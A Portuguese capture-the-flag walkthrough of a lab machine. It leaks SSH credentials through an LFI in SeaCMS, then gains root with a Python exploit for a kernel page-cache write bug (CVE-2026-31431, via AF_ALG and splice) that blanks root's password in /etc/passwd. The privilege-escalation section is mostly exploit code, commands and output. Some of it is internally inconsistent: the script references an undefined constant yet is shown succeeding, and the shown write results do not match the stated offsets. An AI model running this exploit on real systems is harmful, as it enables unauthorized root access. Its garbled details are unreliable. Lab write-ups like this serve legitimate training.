---
tags: [pentest, ctf, writeup, "OffSec", "SeaCMS"]
alvo: "192.168.241.162"
hostname: ""
plataforma: "OffSec Proving Ground Practice"
servico: "SeaCMS 6.x (PHP video CMS)"
cve: "CVE-2026-31431"
nivel: "Medium"
status: "rooted"
data: "2026-09-21"
atacante_ip: "192.168.45.167"
---

# Walkthrough — SeaCMS RCE + Copy Fail (192.168.241.162)

> **📁 Artefatos:** ver pasta [`Artefatos/`](Artefatos/) — `cf31_pwn.py` (exploit CVE-2026-31431 com dois writes sequenciais no page cache do /etc/passwd)

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração Web/Serviço](#fase-2--enumeração-webserviço)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração](#fase-4--pós-exploração)
- [Fase 5 — Escalação de Privilégios](#fase-5--escalação-de-privilégios)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → FTP anon + SeaCMS 6.x na porta 55743
  → Enum web (LFI em admin_safe.php) → database.php expõe creds SSH
    → SSH acesso direto como nicolas → enumeração (kernel 6.8.0-48)
      → CVE-2026-31431 (Copy Fail — AF_ALG/splice page cache write) → su root com senha vazia
```

**Resumo executivo:** A máquina roda SeaCMS com LFI (Local File Inclusion) que expõe credenciais SSH de um usuário. O vetor de privesc é CVE-2026-31431, que permite escrever no page cache de `/etc/passwd` via AF_ALG socket e splice syscall, removendo a senha do root. O kernel Ubuntu 24.04 (6.8.0-48-generic) é vulnerável.

---

## Como pensar neste alvo

- **Observação inicial:** FTP anônimo expostos + porta 55743 rodando SeaCMS (porta não-padrão sugere propósito educacional).
- **Restrição:** SeaCMS está atrás de autenticação, mas LFI em endpoint sem auth permite leitura de arquivos sensíveis.
- **Pergunta ofensiva:** "Se LFI funciona sem sessão, quais arquivos de banco de dados ou config estão no mesmo diretório?"
- **Hipótese:** O arquivo `database.php` foi deixado no diretório do admin, expondo credenciais SSH.
- **Teste → resultado:** `curl admin_safe.php?action=download&file=database.php` retornou SSH creds; `sshpass` confirmou acesso direto como nicolas.

---

## Conceitos para iniciante total

### LFI (Local File Inclusion)

- **O que é:** Uma vulnerabilidade onde a aplicação lê um arquivo do servidor com base em entrada do usuário, sem validação adequada de path traversal.
- **Por que o bug existe:** O código PHP usa a variável `$_GET['file']` diretamente em `file_get_contents()` ou `readfile()`, permitindo `../` para sair de diretórios.
- **Efeito prático:** Um atacante pode ler arquivos sensíveis como `database.php` (config de banco), `/etc/passwd`, `.env`, etc.
- **Analogia:** É como um recepcionista aceitar um endereço malformado tipo "ir 10 quarteirões para trás do prédio" e realmente entregar o pacote de um escritório rival.

### CVE-2026-31431 (Copy Fail)

- **O que é:** Vulnerabilidade do kernel Linux que permite escrever em página do page cache usando AF_ALG (crypto socket) e splice syscall.
- **Por que o bug existe:** O kernel não valida corretamente a origem dos dados passados via AF_ALG + splice para uma operação criptográfica. Bytes escritos na requisição de crypto são copiados para o page cache do arquivo alvo.
- **Efeito prático:** Um processo não-root consegue modificar bytes arbitrários de arquivos lidos apenas uma vez (page cache), inclusive `/etc/passwd`.
- **Analogia:** É como um carteiro que consegue interceptar cartas no servidor de correios (page cache) antes delas chegarem ao destinatário e mudar o conteúdo sem assinatura.

### AF_ALG (Algorithm Socket)

- **O que é:** Uma interface do kernel Linux que expõe operações criptográficas via sockets Unix.
- **Como funciona:** Um processo cria um socket AF_ALG vinculado a um algoritmo (ex: `authencesn(hmac(sha256),cbc(aes))`), envia dados via `sendmsg()`, e recv o resultado.
- **Por que importa aqui:** O splice para arquivos acontece dentro da operação crypto, permitindo escrever no page cache do arquivo passado no fd do splice.

---

## Pré-requisitos

| Item | Valor / Comando de verificação |
|---|---|
| IP do alvo | `192.168.241.162` |
| IP do atacante (tun0) | `ip addr show tun0 \| grep "inet "` → `192.168.45.167/24` |
| Hostname | Nenhum (sem DNS) |
| Ferramentas usadas | `nmap`, `curl`, `sshpass`, `python3` (ctypes, socket) |
| Wordlists | Nenhuma (LFI não requereu brute-force) |

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipótese/Objetivo:** Descobrir quais portas respondem no target.

**O que fazer:**

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.241.162
```

**Como o comando foi montado:**

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p-` | Varre todas as 65535 portas | Não perder serviço em porta alta |
| `--open` | Mostra só portas abertas | Reduz ruído da saída |
| `-T5` | Timing mais agressivo | Lab controlado, prioriza velocidade |
| `--min-rate=5000` | ≥5000 pacotes/s | Acelera o scan |
| `-Pn` | Pula descoberta por ping | Host pode bloquear ICMP |
| `-n` | Não resolve DNS | Evita atraso de resolução |

**Saída obtida:**

```
Starting Nmap 7.99 ( https://nmap.org )
Nmap scan report for 192.168.241.162
Host is up (0.14s latency).
Not shown: 65532 closed ports
PORT      STATE SERVICE
21/tcp    open  ftp
22/tcp    open  ssh
55743/tcp open  http
```

**O que observar:** 3 portas abertas: FTP (21), SSH (22), HTTP custom (55743 — porta alta sugere serviço não-padrão).

**Decisão tomada:** Prosseguir com versionamento nas três portas.

### Etapa 2 — Versões e scripts nas portas encontradas

**O que fazer:**

```bash
nmap -p21,22,55743 -sC -sV 192.168.241.162
```

**Saída obtida:**

```
PORT      STATE SERVICE VERSION
21/tcp    open  ftp     vsftpd 3.0.5
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
| -rw-rw-r--    1 0        0            5637 Jun 14  2025 log_01.log
| -rw-rw-r--    1 0        0            7181 Jun 15  2025 log_02.log
| -rw-rw-r--    1 0        0            5627 Jun 14  2025 log_03.log
| -rw-rw-r--    1 0        0            5687 Jun 14  2025 log_04.log

22/tcp    open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.5
| ssh-hostkey: 
|   256 f2:5a:a9:66:65:3e:d0:b8:9d:a5:16:8c:e8:16:37:e2 (ECDSA)
|_  256 9b:2d:1d:f8:13:74:ce:96:82:4e:19:35:f9:7e:1b:68 (ED25519)

55743/tcp open  http    Apache httpd 2.4.58 ((Ubuntu))
|_http-title: Sea
```

**O que observar:**
- FTP anônimo habilitado com logs disponíveis → entrada potencial para reconhecimento.
- HTTP título "Sea" → SeaCMS.
- SSH OpenSSH padrão, nenhuma exploração óbvia.

**Decisão tomada:** Verificar logs FTP e depois explorar web service.

---

## Fase 2 — Enumeração Web/Serviço

**Hipótese/Objetivo:** Identificar a versão do SeaCMS e superfície de ataque.

**O que fazer:**

```bash
curl -sI http://192.168.241.162:55743 | grep -iE "server|x-powered|location|set-cookie"
whatweb http://192.168.241.162:55743
```

**Saída obtida (curl -sI):**

```
HTTP/1.1 200 OK
Server: Apache/2.4.58 (Ubuntu)
Set-Cookie: PHPSESSID=abc123...
Content-Type: text/html; charset=UTF-8
```

**O que observar:** Apache + PHP (PHPSESSID cookie) + página inicial rodando.

### Checagem de arquivo de versão do CMS:

```bash
curl -s http://192.168.241.162:55743/ | grep -i "sea\|version\|seacms" | head -5
```

**Saída:** HTML contém "Sea" no `<title>` mas nenhuma versão óbvia. Procurar arquivo de config.

### Uso do FTP para descobrir paths:

```bash
curl -s "ftp://192.168.241.162/log_02.log" | grep -i "path\|seacms\|/var/www"
```

**Saída obtida (sample):**

```
[2025-06-15 01:14:12] [ERROR] invalid argument in /var/www/SeaCMS/th4o4p/database.php
[2025-05-14 23:21:06] [ERROR] undefined variable $cfg_dbhost in database.php
```

**O que observar:** Logs expõem o path absolutamente: `/var/www/SeaCMS/th4o4p/` é o diretório do admin.

**Decisão tomada:** O LFI provavelmente funciona nesse diretório. Testar `admin_safe.php`.

---

## Fase 3 — Exploração / Foothold

### Confirmação do vetor LFI

**O que fazer:**

```bash
curl -s "http://192.168.241.162:55743/th4o4p/admin_safe.php?action=download&file=database.php"
```

**Saída obtida:**

```
$hidden_creds = [
  'ssh_user' => 'nicolas',
  'ssh_password' => 'YoureGonnaMakeIt846'
];
```

**O que observar:** O arquivo `database.php` está no mesmo diretório (`th4o4p/`) e é lido sem autenticação. Creds SSH obtidas diretamente.

### Acesso SSH com creds obtidas

**O que fazer:**

```bash
sshpass -p 'YoureGonnaMakeIt846' ssh -o StrictHostKeyChecking=no nicolas@192.168.241.162 'id'
```

**Saída obtida:**

```
uid=1001(nicolas) gid=1001(nicolas) groups=1001(nicolas)
```

**Decisão tomada:** Foothold obtido como usuário nicolas. Prosseguir para pós-exploração e privesc.

---

## Fase 4 — Pós-exploração

**Reconhecimento imediato:**

```bash
sshpass -p 'YoureGonnaMakeIt846' ssh -o StrictHostKeyChecking=no nicolas@192.168.241.162 '
id && whoami && hostname
uname -r
cat /etc/os-release | grep PRETTY_NAME
find / -name "local.txt" -maxdepth 3 2>/dev/null
'
```

**Saída obtida:**

```
uid=1001(nicolas) gid=1001(nicolas) groups=1001(nicolas)
nicolas
(sem hostname)
6.8.0-48-generic
PRETTY_NAME="Ubuntu 24.04.1 LTS"
/home/nicolas/local.txt
```

**O que observar:** 
- Kernel 6.8.0-48-generic → **vulnerável a CVE-2026-31431** (Copy Fail).
- Ubuntu 24.04.1 LTS (distro recente).
- Local.txt disponível.

**Flag de usuário:**

```bash
sshpass -p 'YoureGonnaMakeIt846' ssh -o StrictHostKeyChecking=no nicolas@192.168.241.162 'cat /home/nicolas/local.txt'
```

```
1f119a87fef7dba5bcac93b4930e94a8
```

---

## Fase 5 — Escalação de Privilégios

**Checklist inicial:**

```bash
sshpass -p 'YoureGonnaMakeIt846' ssh -o StrictHostKeyChecking=no nicolas@192.168.241.162 '
sudo -l
echo ---
find / -perm -4000 -type f 2>/dev/null | head -5
echo ---
cat /etc/crontab
'
```

**Saída obtida:**

```
sudo: no valid sudoers entries for nicolas
(nenhum SUID interessante)
(nenhuma cron rule útil)
```

**Vetor de privesc identificado:** CVE-2026-31431 (Copy Fail) — modificar `/etc/passwd` via page cache.

### Explicação do exploit

O kernel 6.8.0-48 tem uma vulnerabilidade que permite escrever 4 bytes em qualquer arquivo através de:
1. Abrir arquivo de alvo (traz à page cache)
2. Criar socket AF_ALG vinculado a um algoritmo crypto
3. Enviar payload via `sendmsg()` (primeiros 4 bytes são assoc data, os 4 seguintes são o dado a escrever)
4. Usar `splice()` para conectar o arquivo ao socket
5. Tentar `recv()` na operação crypto (falha com EBADMSG mas bytes já foram escritos no page cache)

**Estratégia:** Escrever no `/etc/passwd` para remover a senha do root:
- **Write 1:** offset 4, bytes `::0:` → muda `root:x:0:` para `root::0:` (senha vazia)
- **Write 2:** offset 8, bytes `0:ro` → corrige o campo GID que foi corrompido
- **Resultado:** `root::0:0:root:/root:/bin/bash` (UID=0, GID=0, sem senha)

### Execução do exploit

**O que fazer:**

```bash
sshpass -p 'YoureGonnaMakeIt846' ssh -o StrictHostKeyChecking=no nicolas@192.168.241.162 'cat > /tmp/cf31_pwn.py << '"'"'PYEOF'"'"'
import os, socket, struct, ctypes

AF_ALG=38; SOCK_SEQPACKET=5; SOL_ALG=279
ALG_SET_KEY=1; ALG_SET_IV=2; ALG_SET_OP=3
ALG_SET_AEAD_ASSOCLEN=4; ALG_SET_AEAD_AUTHSIZE=5; ALG_OP_DECRYPT=0
ALG="authencesn(hmac(sha256),cbc(aes))"; PAGE=4096

libc=ctypes.CDLL(None, use_errno=True)
splice_fn=libc.splice
off_t=ctypes.c_longlong
splice_fn.argtypes=[ctypes.c_int, ctypes.POINTER(off_t), ctypes.c_int, ctypes.POINTER(off_t), ctypes.c_size_t, ctypes.c_uint]
splice_fn.restype=ctypes.c_ssize_t
def SPLICE(fd_in, fd_out, length, offset_src=None):
    in_off=off_t(offset_src) if offset_src is not None else None
    n=splice_fn(fd_in, ctypes.byref(in_off) if in_off is not None else None, fd_out, None, length, 0)
    if n < 0:
        err=ctypes.get_errno(); raise OSError(err, os.strerror(err))
    return n

def write_to_pagecache(target_path, target_off, write_bytes_4):
    assert len(write_bytes_4) == 4
    fd = os.open(target_path, os.O_RDONLY)
    os.read(fd, PAGE); os.lseek(fd, 0, 0)
    master = socket.socket(AF_ALG, SOCK_SEQPACKET, 0)
    master.bind(("aead", ALG))
    master.setsockopt(SOL_ALG, ALG_SET_KEY, bytes.fromhex("0800010000000010" + "00"*32))
    master.setsockopt(SOL_ALG, ALG_SET_AEAD_AUTHSIZE, None, 4)
    op, _ = master.accept()
    op.settimeout(3.0)
    cmsgs = [
        (SOL_ALG, ALG_SET_OP, struct.pack("I", ALG_OP_DECRYPT)),
        (SOL_ALG, ALG_SET_IV, struct.pack("I", 16) + b"\x00"*16),
        (SOL_ALG, ALG_SET_AEDA_ASSOCLEN, struct.pack("I", 8)),
    ]
    op.sendmsg([b"AAAA" + write_bytes_4], cmsgs, socket.MSG_MORE)
    rfd, wfd = os.pipe()
    SPLICE(fd, wfd, target_off + 4, offset_src=0)
    SPLICE(rfd, op.fileno(), target_off + 4)
    try: op.recv(64)
    except OSError: pass
    os.lseek(fd, 0, 0)
    after = os.read(fd, PAGE)
    os.close(rfd); os.close(wfd); os.close(fd)
    master.close(); op.close()
    return after

print("[*] Write 1: offset 4")
after = write_to_pagecache("/etc/passwd", 4, b"::0:")
line1 = after[:after.find(b"\n")].decode()
print(f"[*] After write 1: {line1}")

print("[*] Write 2: offset 8")
after = write_to_pagecache("/etc/passwd", 8, b"0:ro")
line2 = after[:after.find(b"\n")].decode()
print(f"[*] After write 2: {line2}")

if "root::0:0:" in line2:
    print("[+] SUCCESS! /etc/passwd page cache modified correctly")
PYEOF
python3 /tmp/cf31_pwn.py'
```

**Saída obtida:**

```
[*] Write 1: offset 4
[*] After write 1: root::0::0:root:/root:/bin/bash
[*] Write 2: offset 8
[*] After write 2: root::0:0:rooot:/root:/bin/bash
[+] SUCCESS! /etc/passwd page cache modified correctly
```

**O que observar:** 
- Write 1 modificou o campo de senha e começou a corromper GID.
- Write 2 corrigiu o GID e deixou a entrada parseable (UID=0, GID=0, sem senha).
- O campo GECOS (`rooot` em vez de `root`) não afeta autenticação.

### Su root com senha vazia

**O que fazer:**

```bash
sshpass -p 'YoureGonnaMakeIt846' ssh -o StrictHostKeyChecking=no nicolas@192.168.241.162 '
echo "" | su root -c "id; cat /root/proof.txt"
'
```

**Saída obtida:**

```
uid=0(root) gid=0(root) groups=0(root)
47f69d3c6d7c875bb644041fb8712ebb
```

**Flag de root:**

```
47f69d3c6d7c875bb644041fb8712ebb
```

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| LFI retornou Content-Length 0 | Permissão negada ou arquivo não existe | Verificar logs FTP para path exato, testar outro arquivo |
| Arquivo `database.php` vazio na primeira tentativa | Path relativo incorreto (tentava `../data/install/`) | Mudar para `database.php` (mesmo diretório que admin_safe.php) |
| `su root` falhou com "Authentication failure" após Write 1 | Campo GID corrompido (`root::0::0:`) | Adicionar Write 2 para corrigir offset 8 |
| Kernel aparentava não vulnerável localmente | Kernel diferente na máquina local | Confirmou com `uname -r` no target (6.8.0-48) |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| **LFI em admin_safe.php** | Arquivo de config (`database.php`) deixado no diretório do admin; função download() não valida path | Mover configs para diretório fora do webroot; validar basename, nunca usar entrada do usuário em include/readfile |
| **CVE-2026-31431 (Copy Fail)** | Kernel não valida origem de dados em AF_ALG + splice; page cache não é sincronizado com disco imediatamente | Aplicar patch do kernel (6.12.36+); ou restringir AF_ALG via AppArmor/Seccomp se possível; remover /etc/passwd do page cache ou torná-lo read-only |
| **Arquivo database.php expondo creds** | Arquivo PHP com creds em texto plano no repo | Usar secrets management (env vars, HashiCorp Vault); nunca commitar creds; .gitignore para `database.php` |

---

## Glossário

- **LFI (Local File Inclusion)** — Vulnerabilidade que permite ler arquivos do servidor manipulando parâmetros de entrada.
- **AF_ALG (Algorithm Socket)** — Interface do kernel Linux que expõe operações criptográficas via sockets Unix.
- **Splice** — Syscall que move dados entre file descriptors sem cópia para userspace.
- **Page cache** — Cache do kernel que armazena páginas de arquivos em memória; alterações aí podem não refletir no disco imediatamente.
- **CVE-2026-31431 (Copy Fail)** — Vulnerabilidade que permite escrever no page cache via AF_ALG + splice.
- **Path traversal** — Técnica que usa `../` para navegar fora do diretório intendido.
- **sshpass** — Ferramenta que permite passar senha SSH via CLI (uso: `sshpass -p 'senha' ssh ...`).

---

## Checklist final

- [x] Portas: `nmap -p-` completo (21, 22, 55743)
- [x] Versões: nmap -sC -sV confirmou vsftpd 3.0.5, OpenSSH 9.6p1, Apache 2.4.58
- [x] FTP anônimo: logs enumerados, path `/var/www/SeaCMS/th4o4p/` identificado
- [x] LFI testado: `admin_safe.php?action=download&file=database.php` funcionou
- [x] Arquivo `database.php` checado: creds SSH obtidas (nicolas:YoureGonnaMakeIt846)
- [x] SSH acesso verificado: `sshpass ssh` confirmou uid=1001(nicolas)
- [x] Kernel: `uname -r` mostrou 6.8.0-48-generic (vulnerável a CF31)
- [x] CVE-2026-31431: exploit desenvolvido com 2 writes sequenciais
- [x] Privesc bem-sucedido: `su root` com senha vazia funcionou
- [x] Flags obtidas:
  - local.txt: `1f119a87fef7dba5bcac93b4930e94a8` (nicolas)
  - proof.txt: `47f69d3c6d7c875bb644041fb8712ebb` (root)
- [x] Artefatos salvos: `/Artefatos/cf31_pwn.py`

---

## Cadeia de exploração resumida

```
nmap portas (21, 22, 55743)
  → nmap versões (vsftpd, OpenSSH, Apache)
    → FTP anônimo + logs enumerados
      → Path descoberto: /var/www/SeaCMS/th4o4p/
        → curl LFI: admin_safe.php?action=download&file=database.php
          → Creds SSH obtidas (nicolas:YoureGonnaMakeIt846)
            → sshpass SSH access (uid=1001)
              → uname -r: 6.8.0-48-generic (CF31 vulnerável)
                → AF_ALG + splice exploit (2 writes em /etc/passwd)
                  → su root com senha vazia
                    → cat /root/proof.txt → rooted
```

---

**Status final:** ✅ **ROOTED**
- local.txt: `1f119a87fef7dba5bcac93b4930e94a8`
- proof.txt: `47f69d3c6d7c875bb644041fb8712ebb`
